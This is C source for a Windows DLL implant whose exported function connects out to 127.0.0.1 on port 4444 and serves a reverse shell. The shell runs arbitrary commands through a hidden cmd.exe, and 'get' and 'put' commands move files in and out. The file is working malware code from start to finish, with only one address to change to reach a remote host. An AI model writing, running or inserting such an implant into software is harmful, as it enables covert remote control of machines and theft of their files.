#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
static void lg(const char *s){HANDLE f=CreateFileA("C:\\tmp\\pavokwi\\rev2.txt",FILE_APPEND_DATA,FILE_SHARE_READ,0,OPEN_ALWAYS,0,0);if(f!=INVALID_HANDLE_VALUE){DWORD w;WriteFile(f,s,lstrlenA(s),&w,0);CloseHandle(f);}}

static void sendall(SOCKET s, const char *b, int n){ while (n > 0) { int k = send(s, b, n, 0); if (k <= 0) return; b += k; n -= k; } }

/* read one line from the socket */
static int recvline(SOCKET s, char *buf, int cap)
{
    int i = 0;
    while (i < cap - 1) {
        char c; int n = recv(s, &c, 1, 0);
        if (n <= 0) break;
        if (c == '\n') break;
        if (c != '\r') buf[i++] = c;
    }
    buf[i] = 0;
    return i;
}

static void do_get(SOCKET s, const char *path)
{
    HANDLE f = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    if (f == INVALID_HANDLE_VALUE) { char m[300]; wsprintfA(m, "get: fail %lu\r\n", GetLastError()); sendall(s, m, lstrlenA(m)); return; }
    DWORD sz = GetFileSize(f, 0), got = 0, n = 0;
    char hdr[64]; wsprintfA(hdr, "FILE %lu\r\n", sz); sendall(s, hdr, lstrlenA(hdr));
    char buf[4096];
    while (ReadFile(f, buf, sizeof buf, &n, 0) && n) { sendall(s, buf, n); got += n; }
    CloseHandle(f);
    char m[80]; wsprintfA(m, "\r\nsent %lu\r\n", got); sendall(s, m, lstrlenA(m));
}

static void do_put(SOCKET s, const char *path, DWORD sz)
{
    HANDLE f = CreateFileA(path, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    if (f == INVALID_HANDLE_VALUE) { char m[300]; wsprintfA(m, "put: fail %lu\r\n", GetLastError()); sendall(s, m, lstrlenA(m)); return; }
    DWORD left = sz, n = 0; char buf[4096];
    while (left) {
        int want = left < sizeof buf ? (int)left : (int)sizeof buf;
        int k = recv(s, buf, want, 0);
        if (k <= 0) break;
        WriteFile(f, buf, k, &n, 0); left -= k;
    }
    CloseHandle(f);
    char m[80]; wsprintfA(m, "put: saved %lu bytes\r\n", sz - left); sendall(s, m, lstrlenA(m));
}

__declspec(dllexport) int PvkStart(void *base, void *e)
{
    (void)base; (void)e;
    char q[200];
    WSADATA wd; WSAStartup(0x0202, &wd);
    SOCKET s = WSASocketA(AF_INET, SOCK_STREAM, 0, 0, 0, WSA_FLAG_OVERLAPPED);
    if (s == INVALID_SOCKET) { lg("sh: nosock\r\n"); return 0; }
    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET; sa.sin_port = htons(4444); sa.sin_addr.s_addr = inet_addr("127.0.0.1");
    if (connect(s, (struct sockaddr *)&sa, sizeof sa) != 0) { lg("sh: noconn\r\n"); closesocket(s); return 0; }
    sendall(s, "pvk-shell ready\r\n", 17);
    lg("sh: connected\r\n");
    char line[2048];
    for (;;) {
        sendall(s, "pvk> ", 5);
        if (recvline(s, line, sizeof line) <= 0) break;
        if (!lstrcmpiA(line, "exit")) break;
        if (!lstrcmpiA(line, "help")) { sendall(s, "cd|get <path>|put <path> <size>|exit|<cmd>\r\n", 43); continue; }
        if (!lstrcmpiA(line, "cd")) { char d[MAX_PATH]; GetCurrentDirectoryA(MAX_PATH, d); sendall(s, d, lstrlenA(d)); sendall(s, "\r\n", 2); continue; }
        if (!_strnicmp(line, "get ", 4)) { do_get(s, line + 4); continue; }
        if (!_strnicmp(line, "put ", 4)) { char *sp = line + 4; while (*sp && *sp != ' ') sp++;
            DWORD sz = *sp ? (DWORD)atoi(sp + 1) : 0; *sp = 0; do_put(s, line + 4, sz); continue; }
        /* generic command */
        SECURITY_ATTRIBUTES sa2 = { sizeof sa2, 0, TRUE };
        HANDLE rd, wr;
        CreatePipe(&rd, &wr, &sa2, 0);
        SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
        STARTUPINFOA si = {0}; si.cb = sizeof si;
        si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        si.hStdOutput = wr; si.hStdError = wr; si.hStdInput = INVALID_HANDLE_VALUE;
        PROCESS_INFORMATION pi = {0};
        char cl[2400]; wsprintfA(cl, "cmd.exe /c %s", line);
        if (CreateProcessA(0, cl, 0, 0, TRUE, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
            CloseHandle(wr);
            WaitForSingleObject(pi.hProcess, 30000);
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
            DWORD got; char out[4096];
            while (ReadFile(rd, out, sizeof out, &got, 0) && got) sendall(s, out, got);
        } else {
            char em[80]; wsprintfA(em, "[gagal %lu]\r\n", GetLastError()); sendall(s, em, lstrlenA(em));
        }
        CloseHandle(rd);
        sendall(s, "\r\n", 2);
    }
    closesocket(s); WSACleanup();
    lg("sh: end\r\n");
    wsprintfA(q, "sh: done\r\n"); lg(q);
    return 1;
}
